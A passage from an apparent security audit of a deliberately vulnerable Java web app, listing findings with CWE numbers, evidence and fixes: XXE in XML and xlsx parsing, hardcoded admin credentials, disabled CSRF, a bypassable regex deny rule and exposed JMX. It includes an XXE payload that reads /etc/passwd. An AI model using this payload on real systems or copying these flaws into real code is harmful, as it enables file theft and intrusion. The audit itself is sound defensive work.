```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: `@ProjectedPayload` with `@XBRead` causes Spring Data Web Projection to evaluate XPath against the request body using an XML parser that resolves external entities (CVE-2018-1259 in Spring Data Commons). The XPath result (`user.getUserName()`) is reflected in the HTTP response, so an attacker can send `<!DOCTYPE ...<!ENTITY xxe SYSTEM "file:///etc/passwd">...><userName>&xxe;</userName>` and read the file contents directly from the response at `POST /xxe/xmlbeam/vuln`.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XXE via malicious XLSX upload in Apache POI
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: An attacker uploads a crafted `.xlsx` file (e.g., with a malicious `[Content_Types].xml` or other embedded XML part) to `/ooxml/readxlsx`. Apache POI versions ≤ 3.14 parse the OOXML parts with an XML parser that does not disable external entities, so the attacker's injected external entity definitions are resolved. This allows reading arbitrary local files on the server (exfiltrated via the cell content or out-of-band), SSRF to internal endpoints, and, depending on parser configuration, DoS (billion laughs). Fix: upgrade poi-ooxml to ≥ 3.15 (as noted in the code comments) or disable external entity resolution on the underlying parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE via malicious xlsx file parsing (xlsx-streamer)
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: xlsx-streamer versions below 2.1.0 parse the embedded XML parts (e.g. `xl/workbook.xml`) of an uploaded xlsx without disabling external entities. An attacker uploads a crafted xlsx containing an XXE payload in the XML declaration of `xl/workbook.xml` (e.g. an external DTD referencing a file or URL), and the `POST /xlsx-streamer/readxlsx` endpoint parses it, allowing arbitrary file read, SSRF, or internal network probing. Fix by upgrading xlsx-streamer to ≥2.1.0 or disabling DTDs/external entities in the underlying SAX parser.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:110-115`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: User credentials are hardcoded in source code in plaintext, with no `PasswordEncoder` applied. Anyone with access to the source or the compiled artifact (or decompiled code) obtains valid login credentials for the `admin` account, which has the `ADMIN` role. Additionally, because no `PasswordEncoder` is configured, passwords are not hashed. Credentials should be externalized (e.g., environment variables/vault) and stored using `BCryptPasswordEncoder`.

### [MEDIUM] CSRF protection disabled by default via configurable matcher
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:31-32,45-59`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
if (!csrfEnabled) {
    return false;
}
```
- **Explanation**: The custom `RequestMatcher` returns `false` (no CSRF validation) whenever the `joychou.security.csrf.enabled` property is false — which is the declared default. This effectively disables CSRF protection for all state-changing requests application-wide unless the property is explicitly enabled, allowing an attacker to perform cross-site state-changing actions (e.g., authenticated POSTs) on behalf of a logged-in victim.

### [MEDIUM] Case-sensitive regex deny-list can be bypassed (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-185
- **Evidence**:
```java
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: The deny rule relies on a case-sensitive regex to block access to a sensitive path. On case-insensitive file systems (e.g., Windows, macOS) or behind path-normalizing proxies, requesting `/BLACK_PATH`, `/Black_Path`, or `/black_path/` variants can bypass the matcher while still resolving to the same protected resource, exposing a path that was intended to be forbidden. Security-critical paths should be blocked case-insensitively (`(?i)`) or by a deny-list that is not regex/matcher-based.

## src/main/resources/logback-online.xml

### [LOW] Insecure configuration: JMX configurator enabled exposes logging management via JMX
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers a Logback JMX MBean that allows runtime modification of logger levels and appender configuration (including adding appenders that could write attacker-controlled content to files/sockets) by anyone with access to the platform MBean server. If the JVM is started with JMX remote monitoring enabled (e.g., `-Dcom.sun.management.jmxremote.port=...`) without authentication/SSL, or the JMX connector is exposed over an unauthenticated channel, an attacker can alter or disable logging and reconfigure appenders to exfiltrate or tamper with log data.
